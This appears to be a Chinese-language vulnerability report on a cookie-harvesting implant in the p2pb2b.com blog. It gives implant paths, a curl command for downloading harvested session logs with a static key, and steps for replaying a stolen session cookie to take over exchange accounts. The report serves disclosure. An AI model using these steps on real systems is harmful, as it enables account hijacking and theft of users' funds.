# p2pb2b /blog 采集植入物：静态密钥匿名下载会话日志 → 账号接管

## 入口
- 主通道：`GET https://p2pb2b.com/blog/?i37441r=<32hex key>`（任意 WP 路径均可，如 `/blog/zz-no-such-page/?i37441r=…`）
- 备份通道：`GET https://p2pb2b.com/blog/wp-content/uploads/i37482b3f9c1.php?s=<32hex key>`（回显 b.log）
- 植入物源码（只读定位用）：`wp-content/mu-plugins/zzz-i37441.php`（第 9 行 `secret=<32hex>`，第 20–24 行 `hash_equals` 命中即输出 c.log+b.log 并 exit）；`wp-content/uploads/i37482b3f9c1.php`（第 5 行 `$S` 同密钥，第 11–14 行 `?s=` 回显 b.log）

## 原理
采集器把访客的 `p2pb2b_session` 与 `XSRF-TOKEN` 明文写盘到 c.log / b.log；读日志仅由一个静态 32 位 hex 密钥保护（`hash_equals` 比对），无 Cookie、无登录即可经 Cloudflare 取回。日志持续累积，直到植入物自毁。

## 复现步骤

### 0) 前置
- 取得静态密钥（来自植入物源码读取通道，公开页面/首页不含该密钥）
- 植入物有效期内在役

### 1) 匿名读日志（不带任何 Cookie）
```
curl --noproxy '*' -A "$ARTEX_UA" 'https://p2pb2b.com/blog/?i37441r=<key>'
```
判据：
- HTTP 200、`content-type: text/plain; charset=utf-8`、`cache-control: no-store`、`x-robots-tag: noindex`
- 正文以 `== c.log` 与 `== b.log` 分段
- b.log 每行字段：`t / i / p / sess / xsrf / wp / ip / xff / ua / ref / host`

### 2) 阴性对照（证明仅密钥正确才泄露）
- 无 `i37441r` 参数 `GET /blog/` → 200 text/html 正常页面，正文无 `== c.log`
- 错误密钥（如 `deadbeef…`）→ 同样返回正常 HTML，无日志段
- beacon 无 `s` 参数 → 200、42B image/gif

### 3) 端到端闭环（浏览即落盘 → 下载 → 接管）
```
① 用自有已登录会话（Cookie: p2pb2b_session=<自有>; XSRF-TOKEN=<自有>）
   访问一次 GET https://p2pb2b.com/blog/   → 200
② 服务端计数 s/x 各 +1；再匿名下载日志，c.log 出现该会话新行
   （含 sess/xsrf 长度、ip/xff、ua）
③ 取该记录中的 sess 值作 Cookie 重放：
   GET https://p2pb2b.com/v2/user/info
   Cookie: p2pb2b_session=<从日志取回的 244B 值>
   → 200 {"response":{"LOGINED":true},"status":201,...}
```
即「浏览博客 → 会话明文落盘 → 凭静态密钥匿名下载 → 直接接管账号」。

## 判据
- 匿名（无 Cookie）拿到 text/plain 且含 `== c.log` / `== b.log` = 端点成立
- b.log 中 sess 非空行 = 有效会话凭据；任取一条重放 `/v2/user/info` 得 `LOGINED:true` = 下载即可接管
- 统计只做行数与长度计数，不要导出第三方 Cookie 值

## 常见失败原因
- 密钥错误或已轮换 → 回落正常 HTML（无 `== c.log`），不是端点消失
- 植入物已自毁（本实例约 2026-11-21T04:38Z）→ 应下调为历史暴露
- 执行机走记录/系统代理 → 拿到 CF 边缘页面，必须 `curl --noproxy '*'` / requests `trust_env=False`
- 直接 GET 植入物源码 → 403/0B（执行不泄源），`.bak` 常被 WAF 403，密钥只能从源码读取通道取
- `mu-plugins/` 目录 403 属正常，不代表植入物不存在

## 影响
持有该静态密钥者可在匿名状态下批量下载访客主站会话 Cookie，重放即接管对应账号（读取资金/订单/API Key 等账号内操作）。密钥为硬编码静态值，一旦泄露无法通过登出止损。